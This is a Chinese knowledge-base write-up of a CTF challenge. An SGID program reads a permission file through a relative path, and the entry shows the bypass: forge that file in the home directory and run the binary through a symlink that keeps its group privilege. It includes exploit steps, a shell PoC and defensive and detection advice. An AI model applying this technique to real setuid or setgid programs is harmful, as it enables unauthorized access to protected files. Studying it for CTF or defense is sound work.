---
id: ctf-misc-relative-path-permission-file-forgery-symlink-sgid
title: SGID 程序以相对路径 ./ 读取权限文件：在家目录伪造 permission.txt 绕过检查，并用软链接而非 cp 运行原程序保留权限读 flag
type: scenario
domain: ctf
path: ctf/misc
technique: relative-path-permission-forgery-symlink-preserve-sgid
tags:
- ctf
- misc
- linux
- relative-path
- symlink
- sgid
- permission-forgery
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1415
  verified_at: '2026-12-20T08:57:41+08:00'
  notes: 按原文核对：fopen("./permission.txt") 相对路径 + strncmp(permission,"yes",3) 通过后打印 flag，ln -s 保留原程序属主/SGID，cp 后属主变自己读不了 flag，与原文一致；原题二进制名/组名/账号已做占位脱敏。原文无版本标注。
url: /docs/ctf/misc/ctf-misc-relative-path-permission-file-forgery-symlink-sgid/
draft: false
kb_aliases:
- 相对路径配置文件伪造
- permission.txt 伪造
- 软链接保留 SGID
- 软链接运行原程序
- 当前目录伪造权限文件
- relative path permission forgery
---

## 一句话结论

SUID/SGID 程序 `permcheck` 先用绝对路径读受保护的 `flag.txt`，再用**相对路径** `fopen("./permission.txt")` 读取权限文件并 `strncmp(permission, "yes", 3)`，通过后打印 flag；题目目录不可写且没有 `permission.txt`，因此可在自己可写的家目录写入 `permission.txt` 内容 `yes`，再用 `ln -s <原程序绝对路径> ~/` 在 cwd=家目录运行该软链接——软链接保留原程序的属主/SGID 与权限身份，检查通过后即可读出 flag（直接 `cp` 会把文件属主变成自己、丢失 SGID，读不了 flag）。

## 原理

- **相对路径解析基于 cwd**：`fopen("./permission.txt")` 相对进程当前工作目录，而不是可执行文件所在目录。攻击者把 cwd 变成自己可写的目录并放置伪造的 `permission.txt`（内容以 `yes` 开头）即可通过 `strncmp` 检查。
- **权限留在程序而非数据**：`flag.txt` 权限为 `-r--r----- svcuser appgrp`，可执行文件为 `-rwxr-sr-x svcuser appgrp`（setgid 位，属组为 appgrp）。执行 SGID 程序时进程的有效组变为该组，才可读 `flag.txt`。
- **为何不能 cp**：`cp` 到用户家目录后新文件属主为当前用户、setgid 位丢失（普通用户不能保留别人的 SGID/属主），运行它不再具备 appgrp 组身份，输出不了 flag。
- **软链接保留原文件身份**：`ln -s /problems/<dir>/permcheck ~/` 后执行 `~/permcheck`，内核沿链接执行原文件的 inode（属主 svcuser、SGID 位不变），进程仍以原组身份运行；同时 cwd 是家目录，相对路径读到伪造的 `permission.txt`。
- 源码判定细节：`fscanf` 读 5 次后 `permission[5]='\0'`，实际 `strncmp(permission, yes, 3)` 只比较前 3 个字符，`yes` 即可满足。

## 触发条件

- 目标程序用相对路径读取权限/配置/白名单等控制文件，且该路径可由运行者的 cwd 影响。
- 存在 SUID/SGID 或特殊属组权限，使程序能读到普通用户读不了的 flag。
- 题目目录对用户不可写（不能直接在其下放 permission.txt）。
- 攻击者可在家目录等可写目录创建文件并执行软链接。

## 利用步骤

1. 读源码：`fopen("/problems/.../flag.txt","r")`（绝对路径，需程序身份）与 `fopen("./permission.txt","r")`（相对路径）；`strncmp(permission, "yes", 3)` 通过后打印 flag。
2. `ls -al` 看目录：无 `permission.txt`；`flag.txt` 属 `svcuser appgrp` 仅同组可读；可执行文件 `-rwxr-sr-x ... appgrp` 带 SGID。
3. 在家目录创建伪造文件：`echo yes > ~/permission.txt`。
4. 不要 `cp` 程序（会失去属主/SGID）；改用软链接并执行：
   ```bash
   ln -s /problems/appgrp_<hash>/permcheck ~/
   cd ~ && ./permcheck
   ```
5. 程序通过 permission 检查并以原组身份读出 `flag.txt`，输出 flag。

## PoC

```c
/* 关键逻辑（原文源码） */
file = fopen("/problems/.../flag.txt", "r");      /* 绝对路径，依赖程序组权限 */
file = fopen("./permission.txt", "r");            /* 相对路径，可被 cwd 控制 */
for (i = 0; i < 5; i++) fscanf(file, "%s", permission);
permission[5] = '\0';
if (!strncmp(permission, "yes", 3)) {
    printf("You have the write permissions.\n%s\n", flag);
}
```

```bash
# 期望权限（ls -al）
# -rwxr-sr-x 1 svcuser appgrp  permcheck   (SGID)
# -r--r----- 1 svcuser appgrp  flag.txt

user@host:~$ echo yes > permission.txt
user@host:~$ cp /problems/.../permcheck .   # 失败做法：属主变自己，读不了 flag
user@host:~$ ln -s /problems/.../permcheck ~/permcheck
user@host:~$ cd ~ && ./permcheck
You have the write permissions.
FLAG{...}
```

## 变体与关联

- 同类“相对路径 + 可写目录”利用：[[pentest-privilege-escalation-sudo-wrapper-numeric-arg-check-symlink-cat]]（可写 cwd 建相对软链接绕过 sudo 包装脚本校验）；压缩包软链接类 [[web-generic-file-upload-archive-symlink-extract-read-write]]。
- 变体：程序若 `chdir` 到自身目录或用 `realpath`/绝对路径读取，则伪造无效；若目录可写可直接在题目目录放文件。
- 变体：SUID 程序同理需 `ln -s`/直接执行原路径保留 SUID；`LD_PRELOAD` 可辅助在 SUID 下不可用（被忽略）。
- 边界：Linux 内核 `fs.protected_symlinks`/`protected_hardlinks` 对 sticky 目录的链接有限制（本题为自家目录跨目录软链接，不受影响）。

## 检测与防御

- 开发：读配置/权限文件用基于自身目录的绝对路径（`readlink("/proc/self/exe")` 或编译期路径），`O_NOFOLLOW`，并校验属主与权限；不要用 `./` 依赖 cwd。
- 运维：SUID/SGID 程序应避免读取运行者可控制的 cwd 下相对路径文件；启用 `fs.protected_symlinks`、挂载 `nosuid` 的可写分区。
- 检测：SUID/SGID 程序中 `fopen("./`、`open("` 相对路径调用；普通用户目录出现与被保护程序同名的 `permission`/配置文件。
